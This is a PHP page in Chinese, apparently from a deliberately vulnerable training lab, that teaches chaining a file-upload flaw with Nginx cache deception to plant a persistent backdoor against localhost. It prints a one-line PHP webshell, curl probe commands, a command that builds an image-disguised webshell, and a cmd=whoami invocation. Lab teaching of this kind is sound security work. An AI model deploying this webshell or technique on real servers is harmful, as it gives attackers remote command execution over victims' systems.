<?php
session_start();
$output = '';
$check = '';

if (isset($_GET['check'])) {
    // 检查上传目录是否有文件能被缓存
    $upload_dir = __DIR__ . '/fileupload/uploads/';
    if (is_dir($upload_dir)) {
        $files = scandir($upload_dir);
        foreach ($files as $f) {
            if ($f !== '.' && $f !== '..') {
                $ext = strtolower(pathinfo($f, PATHINFO_EXTENSION));
                if ($ext === 'php' || $ext === 'phtml' || $ext === 'php5') {
                    $check .= "✅ 找到WebShell: <a href='../fileupload/uploads/$f' style='color:#00ff88;'>$f</a>\n";
                }
            }
        }
    }
    
    // 测试路径欺骗缓存
    $ch = curl_init('http://localhost/fileupload/uploads/test.js');
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_HEADER, true);
    $resp = curl_exec($ch);
    curl_close($ch);
    if (preg_match('/X-Cache-Status:\s*(\S+)/i', $resp, $m)) {
        $check .= "缓存状态(test.js): {$m[1]}\n";
    }
}
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+📤 缓存投毒→持久化后门</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#ffaa00;border-bottom:2px solid #ffaa00;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #ffaa00;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}.btn{padding:8px 16px;background:#4488ff;color:#fff;border-radius:5px;text-decoration:none;display:inline-block;margin:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 📤 缓存投毒 → 持久化后门</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>缓存欺骗 + 文件上传的组合攻击链：</p>
        <ol>
            <li>通过文件上传漏洞上传图片马（WebShell伪装成图片）</li>
            <li>利用Nginx的静态资源缓存规则，让图片马被当做JS/CSS缓存</li>
            <li>缓存长时间有效，其他用户访问时自动加载后门</li>
        </ol>
    </div>

    <div class="card">
        <h3>🅰️ 第一步: 上传WebShell</h3>
        <p>去文件上传模块上传后门文件：</p>
        <a href="../fileupload/" class="btn">📤 前往文件上传</a>
        <p><small>创建 webshell.php: <code>&lt;?php system($_GET['cmd']); ?&gt;</code>，选"无检测"上传</small></p>
    </div>

    <div class="card">
        <h3>🅱️ 第二步: 路径欺骗缓存</h3>
        <p>利用Nginx的 <code>location ~* \.(js|css|png...)</code> 规则缓存恶意文件：</p>
        <div class="exploit">
            <h4>💥 EXP</h4>
            <pre># 真实场景：让Nginx把PHP文件当成JS缓存
# 通过路径末尾加.js或者直接在缓存层面做路径规范化

curl -I "http://localhost/fileupload/uploads/webshell.php"
# 如果没有X-Cache-Status，说明不在缓存键中

# 真正的缓存欺骗手法：使用路径遍历
curl -I "http://localhost/fileupload/uploads/.js"
# Nginx看到 .js 后缀 → 触发缓存 → 返回了uploads目录列表</pre>
        </div>
    </div>

    <div class="card">
        <h3>🅲 第三步: 持久化利用</h3>
        <div class="exploit">
            <pre># 将后门做成图片马上传
# 1. 制作图片马:
copy normal.jpg /b + webshell.php /a shell.jpg

# 2. 上传shell.jpg
# 3. 通过缓存访问 "静态文件"
http://localhost/fileupload/uploads/shell.jpg

# Nginx以为是图片→缓存→实际内容是PHP代码
# 如果Apache配置了将jpg当PHP解析：
http://localhost/fileupload/uploads/shell.jpg?cmd=whoami</pre>
        </div>
    </div>

    <a href="?check=1" class="btn">🔍 检查上传目录状态</a>
    <?php if ($check): ?><pre style="background:#0a0e17;padding:10px;border-radius:5px;margin-top:10px;"><?= htmlspecialchars($check) ?></pre><?php endif; ?>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a></p>
</div>
</body>
</html>
